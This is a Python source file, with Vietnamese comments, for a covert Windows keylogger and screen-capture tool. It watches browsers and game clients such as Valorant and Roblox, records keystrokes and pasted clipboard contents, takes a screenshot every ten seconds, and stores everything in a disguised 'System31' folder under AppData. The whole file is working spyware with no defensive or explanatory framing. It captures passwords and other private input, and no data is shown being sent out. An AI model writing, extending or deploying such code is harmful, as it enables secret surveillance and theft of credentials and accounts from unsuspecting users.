import os
import time
import threading
import win32gui
import win32process
import psutil
from pynput import keyboard
from PIL import ImageGrab
import pyperclip

# --- CẤU HÌNH ---
TARGET_PROCESSES = [
    "chrome.exe", "msedge.exe", "firefox.exe", "coccoc.exe", "opera.exe", "browser.exe",
    "valorant.exe", "robloxplayerbeta.exe"
]

# Đường dẫn lưu trữ trong AppData để ẩn và lưu trữ lâu dài
APPDATA_DIR = os.path.join(os.environ.get('APPDATA', os.path.expanduser('~')), "System31")
LOG_FILE_PATH = os.path.join(APPDATA_DIR, "System31.txt")
SCREENSHOTS_DIR = os.path.join(APPDATA_DIR, "System31_screenshots")

# Tạo thư mục lưu trữ nếu chưa có
os.makedirs(APPDATA_DIR, exist_ok=True)
os.makedirs(SCREENSHOTS_DIR, exist_ok=True)

last_window_title = ""
keys_buffer = []

def get_active_window_details():
    try:
        hwnd = win32gui.GetForegroundWindow()
        window_title = win32gui.GetWindowText(hwnd)
        _, pid = win32process.GetWindowThreadProcessId(hwnd)
        proc = psutil.Process(pid)
        return proc.name().lower(), window_title
    except Exception:
        return "", ""

def write_to_log(text):
    try:
        with open(LOG_FILE_PATH, "a", encoding="utf-8") as f:
            f.write(text)
    except Exception:
        pass

def flush_buffer():
    global keys_buffer
    if not keys_buffer:
        return
    cleaned = []
    for k in keys_buffer:
        if k == "[BCK]":
            if cleaned: cleaned.pop()
        else:
            cleaned.append(k)
    final_text = "".join(cleaned).strip()
    if final_text:
        write_to_log(f"{final_text} ")
    keys_buffer = []

# --- LUỒNG CHỤP ẢNH MÀN HÌNH ---
def screenshot_thread_func():
    while True:
        try:
            proc_name, window_title = get_active_window_details()
            is_target = any(target in proc_name for target in TARGET_PROCESSES)
            
            if is_target:
                screenshot = ImageGrab.grab()
                # Tạo tên file bằng ngày giờ để tránh trùng lặp và dễ sắp xếp
                timestamp_file = time.strftime("%Y%m%d_%H%M%S")
                timestamp_display = time.strftime("%H:%M:%S")
                
                filename = f"screenshot_{timestamp_file}.png"
                filepath = os.path.join(SCREENSHOTS_DIR, filename)
                screenshot.save(filepath, "PNG")
                
                write_to_log(f"\n   [ẢNH MÀN HÌNH - {timestamp_display} (File: {filename})]\n> ")
        except Exception:
            pass
        time.sleep(10)

# --- XỬ LÝ BÀN PHÍM ---
def on_press(key):
    global last_window_title, keys_buffer
    
    proc_name, window_title = get_active_window_details()
    is_target = any(target in proc_name for target in TARGET_PROCESSES)
    if not is_target:
        return

    if window_title != last_window_title:
        flush_buffer()
        last_window_title = window_title
        write_to_log(f"\n\n[{time.strftime('%H:%M:%S')}] Tại: {window_title}\n> ")

    try:
        if hasattr(key, 'char') and key.char is not None:
            if key.char == '\x16': # Ctrl+V
                flush_buffer()
                try:
                    pasted = pyperclip.paste()
                    write_to_log(f" [ĐÃ PASTE: {pasted}] ")
                except Exception:
                    pass
            else:
                keys_buffer.append(key.char)
        elif key == keyboard.Key.space:
            keys_buffer.append(" ")
        elif key == keyboard.Key.backspace:
            keys_buffer.append("[BCK]")
        elif key == keyboard.Key.enter:
            flush_buffer()
            write_to_log("\n> ")
    except Exception:
        pass

if __name__ == "__main__":
    # Khởi chạy luồng ghi nhận hoạt động
    screenshot_thread = threading.Thread(target=screenshot_thread_func, daemon=True)
    screenshot_thread.start()

    # Lắng nghe bàn phím
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
